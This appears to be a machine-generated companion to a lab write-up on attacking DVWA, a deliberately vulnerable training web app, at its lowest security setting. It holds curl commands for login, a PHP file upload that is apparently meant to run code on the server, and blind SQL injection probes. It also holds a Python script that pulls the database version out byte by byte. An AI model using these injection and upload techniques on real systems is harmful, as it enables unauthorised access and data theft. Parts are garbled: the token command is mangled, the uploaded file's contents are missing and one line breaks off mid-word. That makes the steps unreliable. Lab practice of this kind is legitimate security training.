# dvwa low

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-945209AB2F10CA10`
> Repository: mzet-/ctf-writeups
> Original path: DVWA/dvwa-low.md
> Source: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/DVWA/dvwa-low.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

https://github.com/ethicalhack3r/DVWA Security level: low

## Concept

https://github.com/ethicalhack3r/DVWA Security level: low

## Objective

Reproduce the documented solution for dvwa low and recover the flag.

## Prerequisites

- get user token $ TOKEN=<REDACTED_SECRET> -c dvwa.session -s http://{target_ip}/DVWA/login.php | grep 'user_token' | awk -F 'value=' '{print $2}' | cut -d"'" -f2) get session id $ PHPSESSID=$(grep PHPSESSID dvwa.session | awk -F' ' '{print $7}') log in $ curl -L -b "PHPSESSID=${PHPSESSID};security=low" -v -d "username=admin&password=<REDACTED_SECRET>" http://{target_ip}/DVWA/login

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- File Upload
- Manual exploitation

## Tools

dirb, sqlmap, curl, wget, python, file, hydra

## Phases

### exploitation: File Upload

Perform the documented File Upload step.

```bash
cat > b.php 
EOF

curl -x 127.0.0.1:8080 -L -b "PHPSESSID=${PHPSESSID};security=low" -F "MAX_FILE_SIZE=100000" -F "uploaded=@b.php;filename=b.php" -F "Upload=Upload" http://{target_ip}/DVWA/vulnerabilities/upload/index.php

curl -s -b "PHPSESSID=${PHPSESSID};security=low" http://{target_ip}/DVWA/hackable/uploads/b.php | grep Linux
```

### exploitation: Manual exploitation

detecting (blind) SQLi $ curl -s -x 127.0.0.1:8080 -b "PHPSESSID=${PHPSESSID};security=low" "http://{target_ip}/DVWA/vulnerabilities/sqli_blind/index.php?id=$(rawurlencode "1' and 1=1#")&Submit=Submit" | grep 'User ID' | tail -1 $ curl -s -x 127.0.0.1:8080 -b "PHPSESSID=${PHPSESSID};security=low" "http://{target_ip}/DVWA/vulnerabilities/sqli_blind/index.php?id=$(rawurlencode "1' and 1=0#")&Submit=Submit" | grep 'User ID' | tail -1 Exploitation (retreiving DBMS version): Trigger: $ python p

```bash
cat > py.py << EOF
"""
example output of @@version: 5.7.16-0ubuntu0.16.04.1

first find length of the @@version string:
1' and length(@@version)=7#

iterate thru printable ASCII and retreive @@version string
1' and ascii(substring(@@version,1,1))=0x35#
"""

import requests
import string
from urllib import quote, unquote

proxies = {
    "http" : "http://127.0.0.1:8080/"
}

# initiate HTTP session
session = requests.Session()
session.cookies['security'] = 'low'
session.cookies['PHPSESSID'] = 'pjkq87qc7944tu6deo466g32q1'

u = 'http://{target_ip}/DVWA/vulnerabilities/sqli_blind/index.php?id='

# find length of @@version string
for i in xrange(1, 30):
    payload = "1' and length(@@version)=" + str(i) + "#"
    resp = session.get(u + quote(payload) + "&Submit=Submit", proxies=proxies)

    print "{0}: {1}".format(i, resp.status_code)
    if resp.status_code == 200:
        len = i
        break

version=""

# retreive @@version string
for i in xrange(1, len + 1):
    for c in string.printable:
        payload = "1' and ascii(substring(@@version,{0},1))={1}#".format(i, hex(ord(c)))
        resp = session.get(u + quote(payload) + "&Submit=Submit", proxies=proxies)

        if resp.status_code == 200:
            print payload
            version += c

print version
EOF
```

## Source

- Repository: `mzet-/ctf-writeups`
- Path: `DVWA/dvwa-low.md`
- Commit: `064909ec5c7f2efd92b7d3a78744dddf7d91b8af`
- URL: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/DVWA/dvwa-low.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
